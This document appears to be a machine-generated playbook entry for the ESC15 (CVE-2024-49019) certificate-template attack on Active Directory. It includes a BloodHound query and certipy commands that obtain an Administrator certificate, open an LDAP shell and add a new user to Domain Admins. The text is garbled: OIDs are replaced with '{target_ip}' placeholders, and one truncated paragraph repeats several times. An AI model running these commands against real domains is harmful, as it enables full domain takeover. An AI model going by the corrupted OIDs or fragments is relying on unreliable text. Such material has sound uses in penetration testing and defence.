# Active Directory - Certificate ESC15

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-05CD8DDDEEEDD82B`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-adcs-esc15.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adcs-esc15.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This technique now has a CVE number and was patched on November 12, See Active Directory Certificate Services Elevation of Privilege Vulnerability - CVE-2024-49019 for more information. Requirements: Template Schema Version 1 ENROLLEE_SUPPLIES_SUBJECT = True Exploitation: Detect the vulnerability from BloodHound data using the following cypher query. The Application Policies extension is a proprietary certificate extension with the OID {target_ip}.4.1.311, same as x509 EKUs. It was designed to allow users to specify additional use cases for certificates by utilizing the same OIDs as those in the Enhanced Key Usage extension. If there is a conflict between an Application Policy and an EKU, then M

## Concept

This technique now has a CVE number and was patched on November 12, See Active Directory Certificate Services Elevation of Privilege Vulnerability - CVE-2024-49019 for more information. Requirements: Template Schema Version 1 ENROLLEE_SUPPLIES_SUBJECT = True Exploitation: Detect the vulnerability from BloodHound data using the following cypher query. The Application Policies extension is a proprietary certificate extension with the OID {target_ip}.4.1.311, same as x509 EKUs. It was designed to allow users to specify additional use cases for certificates by utilizing the same OIDs as those in the Enhanced Key Usage extension. If there is a conflict between an Application Policy and an EKU, then M

## Objective

Reproduce the documented solution for Active Directory - Certificate ESC15 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ESC15 - EKUwu Application Policies - CVE-2024-49019
- ESC15 - EKUwu Application Policies - CVE-2024-49019 (command 2)
- ESC15 - EKUwu Application Policies - CVE-2024-49019 (command 3)

## Tools

bloodhound

## Phases

### analysis: ESC15 - EKUwu Application Policies - CVE-2024-49019

This technique now has a CVE number and was patched on November 12, See Active Directory Certificate Services Elevation of Privilege Vulnerability - CVE-2024-49019 for more information. Requirements: Template Schema Version 1 ENROLLEE_SUPPLIES_SUBJECT = True Exploitation: Detect the vulnerability from BloodHound data using the following cypher query. The Application Policies extension is a proprietary certificate extension with the OID {target_ip}.4.1.311, same as x509 EKUs. It was designed to allow

```bash
MATCH p=(:Base)-[:MemberOf*0..]->()-[:Enroll|AllExtendedRights]->(ct:CertTemplate)-[:PublishedTo]->(:EnterpriseCA)-[:TrustedForNTAuth]->(:NTAuthStore)-[:NTAuthStoreFor]->(:Domain) WHERE ct.enrolleesuppliessubject = True AND ct.authenticationenabled = False AND ct.requiresmanagerapproval = False AND ct.schemaversion = 1 RETURN p
```

### analysis: ESC15 - EKUwu Application Policies - CVE-2024-49019 (command 2)

This technique now has a CVE number and was patched on November 12, See Active Directory Certificate Services Elevation of Privilege Vulnerability - CVE-2024-49019 for more information. Requirements: Template Schema Version 1 ENROLLEE_SUPPLIES_SUBJECT = True Exploitation: Detect the vulnerability from BloodHound data using the following cypher query. The Application Policies extension is a proprietary certificate extension with the OID {target_ip}.4.1.311, same as x509 EKUs. It was designed to allow

```bash
certipy req -dc-ip {target_ip} -ca CA -target-ip {target_ip} -u user@domain.com -p 'P@ssw0rd' -template WebServer -upn Administrator@domain.com --application-policies 'Client Authentication'
certipy auth -pfx administrator.pfx -dc-ip {target_ip} -ldap-shell

# in LDAP shell
add_user pentest_user
add_user_to_group pentest_user "Domain Admins"
```

### analysis: ESC15 - EKUwu Application Policies - CVE-2024-49019 (command 3)

This technique now has a CVE number and was patched on November 12, See Active Directory Certificate Services Elevation of Privilege Vulnerability - CVE-2024-49019 for more information. Requirements: Template Schema Version 1 ENROLLEE_SUPPLIES_SUBJECT = True Exploitation: Detect the vulnerability from BloodHound data using the following cypher query. The Application Policies extension is a proprietary certificate extension with the OID {target_ip}.4.1.311, same as x509 EKUs. It was designed to allow

```bash
certipy -req -u user@domain.com -p 'P@ssw0rd' --application-policies "{target_ip}.{target_ip}.2.1" -ca "Lab Root CA" -template WebServer -dc-ip {target_ip} -target-ip {target_ip}
certipy -req -u user@domain.com -p 'P@ssw0rd' -on-behalf-of DOMAIN\\Administrator -Template User -ca "Lab Root CA" -pfx user.pfx -dc-ip {target_ip} -target-ip {target_ip}
certipy auth -pfx administrator.pfx -dc-ip {target_ip}
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-adcs-esc15.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adcs-esc15.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
